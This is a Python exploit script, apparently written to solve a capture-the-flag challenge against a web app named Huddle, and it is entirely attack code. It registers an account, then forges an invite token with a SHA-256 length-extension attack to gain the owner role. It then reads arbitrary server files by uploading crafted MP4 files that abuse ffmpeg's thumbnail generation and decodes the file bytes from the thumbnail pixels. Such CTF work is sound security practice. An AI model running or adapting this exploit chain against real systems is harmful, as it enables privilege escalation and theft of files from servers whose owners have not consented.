import sys, os, json, base64, io, urllib.request, http.cookiejar
sys.path.insert(0,'/home/rassim/ctf/huddle')
from sha256ext import extend
from reader import build_reader, bitplane_palette
from PIL import Image

B = sys.argv[1].rstrip('/')
EMAIL = "rz9@test.local"; PW = "Passw0rd123!"
sid = None

def api(path, obj=None, raw=None, method='POST'):
    h = {}
    if sid: h['Cookie'] = 'sid='+sid
    data = None
    if raw is not None:
        h['Content-Type']='application/octet-stream'; data=raw
    elif obj is not None:
        h['Content-Type']='application/json'; data=json.dumps(obj).encode()
    r = urllib.request.Request(B+path, data=data, headers=h, method=('GET' if data is None else method))
    try:
        resp = urllib.request.urlopen(r, timeout=120)
        body = json.loads(resp.read())
        return body, resp.headers.get_all('Set-Cookie') or []
    except urllib.error.HTTPError as e:
        return json.loads(e.read()), []

def get_raw(path):
    h = {'Cookie':'sid='+sid} if sid else {}
    return urllib.request.urlopen(urllib.request.Request(B+path, headers=h), timeout=120).read()

# 1. register
body, cookies = api('/api/register', {'email':EMAIL,'password':PW})
if 'error' in body:
    body, cookies = api('/api/login', {'email':EMAIL,'password':PW})
for c in cookies:
    if c.startswith('sid='): sid = c.split(';')[0][4:]
print("[+] registered:", body, flush=True)

# 2. invite token + length extension -> owner
inv,_ = api('/api/invite', method='GET')
tok, sig = inv['token'], inv['sig']
data = base64.b64decode(tok)
print("[+] invite payload:", data, flush=True)
for L in range(1, 65):
    ns, nd = extend(sig, data, b'&role=owner', L)
    r,_ = api('/api/join', {'token': base64.b64encode(nd).decode(), 'sig': ns})
    if r.get('ok'):
        print("[+] secret length =", L, "->", r, flush=True); break
else:
    sys.exit("length extension failed")

# 3. enable video messages
r,_ = api('/api/workspace/settings', {'video_messages': True})
print("[+] settings:", r, flush=True)

# 4. arbitrary file read via ffmpeg mp4 dref
def shot(mp4):
    f,_ = api('/api/files/upload', raw=mp4)
    if 'file_id' not in f: return None
    t,_ = api('/api/files/thumbnail', {'file_id': f['file_id']})
    return get_raw(t['thumb_url']) if t.get('ok') else None

def read(path, off=0, w=8, h=4):
    n = w*h; out = bytearray(n)
    for bit in range(8):
        jpg = shot(build_reader(path, w, h, off, bitplane_palette(bit)))
        if jpg is None: return None
        px = list(Image.open(io.BytesIO(jpg)).convert('L').get_flattened_data())
        if len(px) < n: return None
        for i in range(n):
            if px[i] > 128: out[i] |= (1 << bit)
    return bytes(out)

for p in sys.argv[2:]:
    for off in (0, 1, 32, 33):
        d = read(p, off)
        print("[%s @%d] %r" % (p, off, d), flush=True)
        if d is None: break
